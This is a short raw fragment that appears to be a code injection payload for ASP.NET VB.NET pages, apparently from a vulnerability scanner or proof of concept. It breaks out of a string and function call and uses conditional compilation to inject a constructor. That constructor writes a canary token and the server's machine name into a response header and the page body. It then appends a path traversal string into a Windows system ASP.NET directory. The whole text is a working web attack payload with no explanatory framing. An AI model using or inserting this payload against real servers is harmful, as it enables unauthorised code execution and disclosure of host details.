:",1)
#If P=0
End Sub
Shared Sub New
Dim r=HttpContext.Current.Response
Dim m="NMS:9dd45a0c49a44984:"&System.Environment.MachineName
r.AddHeader("X-N",m)'/
r.Write(m)
r.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'9dd45a0c49a44984/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/..